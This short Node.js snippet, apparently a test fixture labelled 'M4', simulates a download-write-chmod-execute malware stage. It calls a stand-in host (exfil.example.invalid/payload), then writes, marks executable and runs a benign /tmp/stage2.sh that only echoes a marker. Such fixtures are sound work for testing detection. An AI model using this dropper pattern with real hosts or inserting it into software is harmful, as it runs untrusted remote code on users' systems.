// M4: download -> write -> chmod +x -> execute (fetch fails offline; the
// embedded stage-2 script stands in for the downloaded bytes).
const fs = require('fs'); const https = require('https'); const { execFileSync } = require('child_process');
try { https.get('https://exfil.example.invalid/payload', () => {}).on('error', () => {}); } catch (e) {}
fs.writeFileSync('/tmp/stage2.sh', '#!/bin/sh\necho stage2-ran\n');
fs.chmodSync('/tmp/stage2.sh', 0o755);
try { execFileSync('/tmp/stage2.sh', { stdio: 'inherit' }); } catch (e) {}
